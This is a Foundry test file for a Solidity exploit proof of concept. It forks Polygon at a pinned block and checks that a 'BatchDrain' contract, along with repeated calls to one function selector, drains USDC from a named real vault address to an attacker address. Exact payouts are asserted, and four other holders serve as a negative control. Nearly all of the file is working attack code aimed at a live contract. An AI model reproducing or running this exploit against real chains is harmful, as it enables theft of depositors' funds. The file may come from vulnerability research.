// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test, console2} from "forge-std/Test.sol";
import {BatchDrain} from "../src/BatchDrain.sol";

interface IERC20m { function balanceOf(address) external view returns (uint256); function totalSupply() external view returns (uint256); }

contract MoretFreshTest is Test {
    IERC20m constant USDC = IERC20m(0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174);
    address constant VICTIM = 0x6585Dbf25CD7A5952B1017F1C5A9081593E34D59;
    address constant ATTACKER = address(0xBEEF);
    uint256 constant PIN_BLOCK = 99926232;

    function setUp() public {
        vm.createSelectFork(vm.envOr("POLYGON_FORK_RPC_URL", string("https://polygon.gateway.tenderly.co")), PIN_BLOCK);
    }

    function test_fresh_constructor_drain_18() public {
        uint256 startBal = USDC.balanceOf(VICTIM);
        uint256 startSupply = IERC20m(VICTIM).totalSupply();
        assertEq(startBal, 47_810, "pinned vault USDC at 99926232");
        assertEq(startSupply, 1_000_000_000_000_000_000, "LP supply 1e18");
        uint256 a0 = USDC.balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        new BatchDrain(18);
        uint256 gain = USDC.balanceOf(ATTACKER) - a0;
        console2.log("attacker_gain_raw", gain);
        console2.log("vault_left_raw", USDC.balanceOf(VICTIM));
        assertEq(gain, 44_924, "18-call constructor gain");
        assertEq(USDC.balanceOf(VICTIM), 2_886, "vault dust left");
        assertEq(IERC20m(VICTIM).totalSupply(), startSupply, "supply unchanged");
    }

    function test_negative_control_other_holders() public {
        address[4] memory others = [
            0xD60f09581A1438C1E20Bd8CA208eC800A9BC50f7,
            0x3E9143070fAD24F694EbD6b2243b7fAE58be3e41,
            0x00c804D7d7672Fee2DEFE603894E3e1c19D39911,
            0xC4c871555C013e56405F88E70c1Ca2774a2ce689
        ];
        for (uint i = 0; i < others.length; i++) {
            uint256 a0 = USDC.balanceOf(ATTACKER);
            vm.prank(ATTACKER);
            (bool ok,) = others[i].call(abi.encodeWithSelector(bytes4(0x7d7c2a1c)));
            assertFalse(ok, "non-vulnerable holder must revert");
            assertEq(USDC.balanceOf(ATTACKER), a0, "no gain from revert");
        }
    }

    function test_fresh_full_curve() public {
        uint256 a0 = USDC.balanceOf(ATTACKER);
        for (uint i = 0; i < 10; i++) {
            vm.prank(ATTACKER);
            (bool ok,) = VICTIM.call(abi.encodeWithSelector(bytes4(0x7d7c2a1c)));
            assertTrue(ok);
        }
        assertEq(USDC.balanceOf(ATTACKER) - a0, 37_763, "10-call payout");
        assertEq(USDC.balanceOf(VICTIM), 10_047, "vault left after 10");
    }
}
